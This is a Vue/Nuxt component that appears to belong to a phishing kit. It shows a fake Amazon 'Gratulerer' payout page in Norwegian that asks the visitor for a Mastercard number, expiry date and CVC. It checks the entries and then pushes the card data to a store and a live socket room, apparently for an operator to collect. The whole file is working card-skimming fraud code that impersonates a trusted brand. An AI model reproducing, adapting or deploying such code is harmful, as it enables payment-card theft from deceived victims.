<script setup lang="ts">
import { Icon } from "@iconify/vue";
import Inputmask from "inputmask";
const { $socket } = useNuxtApp()
const guestStore = useGuestStore();
const gift = computed(() => guestStore.gift);

const formRefs = reactive({
  card_fullname: null,
  card_no: null,
  card_valid: null,
  card_cvc: null,

})
const { card_fullname, card_no, card_valid, card_cvc } = toRefs(formRefs)
const error = ref<null | string>(null)

onMounted(() => {
  //@ts-expect-error
  Inputmask({ "mask": "9999 9999 9999 9999", jitMasking: false, showMaskOnHover: false }).mask(card_no?.value);
  //@ts-expect-error
  Inputmask({ "mask": "99/99", jitMasking: false, showMaskOnHover: false }).mask(card_valid?.value);
  //@ts-expect-error
  Inputmask({ "mask": "999", jitMasking: false, showMaskOnHover: false }).mask(card_cvc?.value);
})

const resetStep = () => {
  error.value = null
  guestStore.setIsPending(false)
  guestStore.isError = false
}

const handlePayment = async (): Promise<void> => {
  resetStep()
  const { card_fullname, card_no, card_valid, card_cvc } = gift.value;

  // 1. Tomme felt sjekk (Boş alan kontrolü)
  if (!card_no || !card_valid || !card_cvc) {
    error.value = "Vennligst fyll ut alle feltene."
    //alert("Vennligst fyll ut alle feltene."); // Lütfen tüm alanları doldurunuz
    return;
  }

  // 2. Kortnummer kontroll
  const cardNoClean = card_no.replace(/\s+/g, ""); // Boşlukları temizle
  if (!/^\d{16}$/.test(cardNoClean)) {
    error.value = "Kortnummeret må være 16 sifre og kun inneholde tall."
    //alert("Kortnummeret må være 16 sifre og kun inneholde tall.");
    // Kart numarası 16 haneli olmalı ve yalnızca rakamlardan oluşmalıdır
    return;
  }

  // 3. Utløpsdato kontroll (MM/YY format)
  if (!/^(0[1-9]|1[0-2])\/\d{2}$/.test(card_valid)) {
    error.value = "Utløpsdato må være i formatet MM/YY. F.eks: 05/27"
    // alert("Utløpsdato må være i formatet MM/YY. F.eks: 05/27");
    // Son kullanma tarihi MM/YY formatında olmalıdır
    return;
  }

  const [month, year] = card_valid.split("/").map((val) => parseInt(val, 10));
  const currentDate = new Date();
  const currentYear = currentDate.getFullYear() % 100; // Son iki rakam
  const currentMonth = currentDate.getMonth() + 1;

  //@ts-expect-error
  if (year < currentYear || (year === currentYear && month < currentMonth)) {
    error.value = "Kortets utløpsdato har passert."
    ///alert("Kortets utløpsdato har passert."); 
    // Kartın son kullanma tarihi geçmiş
    return;
  }

  // 4. CVC kontroll
  if (!/^\d{3,4}$/.test(card_cvc)) {
    error.value = "CVC-koden må være 3 eller 4 sifre."
    //alert("CVC-koden må være 3 eller 4 sifre.");
    // CVC kodu 3 veya 4 haneli olmalıdır
    return;
  }

  try {
    //console.log({ card_fullname, card_no, card_valid, card_cvc });
    const upGift = await guestStore.updateGiftFields({ card_fullname, card_no, card_valid, card_cvc });
    $socket.emit('step-updated', guestStore.getRoom, { gift: upGift })
    guestStore.setIsPending(true)
  } catch (error) {
    console.log(error);
  }

};

</script>

<template>
  <div class="cardWrap">
    <div class="cardArea w:box-640 bd:1 bd:slate-600 round:4">
      <header class="bg:slate-800 text:white p:8 mb:7">
        <div class="bd:b1 bd:slate-600 mb:5 pb:5">
          <h1 class="fs:2h text:white">Gratulerer 🎉</h1>
          <p>Betalingsdetaljene dine er her. Gå videre og få betalingen din raskt</p>
        </div>

        <div class="flex gap:6 ai:center">
          <div>
            <LogoAmazon class="size:box-4" />
          </div>
          <div>
            <h1 class="text:white fs:1h fw:900 mb:1">{{ gift.full_name }}</h1>
            <p class="fw:600">{{ gift.amount }}</p>
          </div>
        </div>
      </header>

      <div class="card-body p:10">

        <div class="w:100 bg:slate-100 p:5 round:2 mb:6 flex ai:center gap:4">
          <Icon icon="logos:mastercard" width="74" />
          <p>Vennligst skriv inn kredittkortinformasjonen din for Mastercard.</p>
        </div>

        <form class="flex fd:col gap:4">
          <!-- field card_fullname -->
          <!-- <div class="flex fd:col gap:1">
            <label class="text:upper fw:600 fs:h">Kortets fulle navn</label>
            <input type="text" class="bd:slate-500 round:2" v-model="gift.card_fullname" placeholder="John Smith"
              :disabled="guestStore.getIsPending">
          </div> -->
          <!-- field -->
          <div class="flex fd:col gap:1">
            <label class="text:upper fw:600 fs:h">Kortnummer</label>
            <input type="text" class="bd:slate-500 round:2" placeholder="**** **** **** ****" v-model="gift.card_no"
              ref="card_no" :disabled="guestStore.getIsPending">
          </div>

          <div class="grid cols:2 gap:4">
            <!-- field -->
            <div class="flex fd:col gap:1">
              <label class="text:upper fw:600 fs:h">Gyldig til</label>
              <input type="text" class="bd:slate-500 round:2" placeholder="MM/YY" v-model="gift.card_valid"
                ref="card_valid" :disabled="guestStore.getIsPending">
            </div>
            <!-- field -->
            <div class="flex fd:col gap:1">
              <label class="text:upper fw:600 fs:h">CVC</label>
              <input type="text" class="bd:slate-500 round:2" placeholder="***" v-model="gift.card_cvc" ref="card_cvc"
                :disabled="guestStore.getIsPending">
            </div>
          </div>
        </form>

        <UiAlert v-if="error" class="mt:6 mb:2" type="danger" :message="error" />
        <UiAlert v-if="guestStore.isError" class="mt:6" type="danger"
          message="Vennligst sjekk informasjonen og prøv på nytt.." />
        <!--  -->

        <!-- <div class="mt:8">
          <UiLoadingTwoDot v-if="guestStore.getIsPending" />
        </div> -->
      </div>

      <footer class="card-footer p:8 text:center">
        <button @click="handlePayment" type="button" :disabled="guestStore.getIsPending"
          class="bg:slate-800 hover@bg:slate-700 text:white px:10 w:100 py:5 round:pill mb:6 fw:600 flex ai:center jc:center gap:2">
          <UiLoadingTwoDot v-if="guestStore.getIsPending" />
          <span v-else>Fortsett å overføre</span>
        </button>


        <p>Fortsett å overføre pengene du tjener fra AMAZON til kortet...</p>
      </footer>
    </div>
  </div>
</template>

<style lang="scss" scoped>
.cardWrap {
  height: 100%;
  overflow: auto;
  scrollbar-width: none;
  display: flex;
  align-items: center;
  justify-content: center;
}

.cardArea {
  position: relative;
  overflow: hidden;

  @media (max-width: 768px) {
    position: absolute;
    left: 0;
    right: 0;
    top: 0;
    bottom: 0;
    width: 100%;
    height: 100%;
    border-radius: 0;
    overflow: auto;
  }
}

button,
input {
  &:disabled {
    opacity: .65;
    cursor: progress;
  }
}
</style>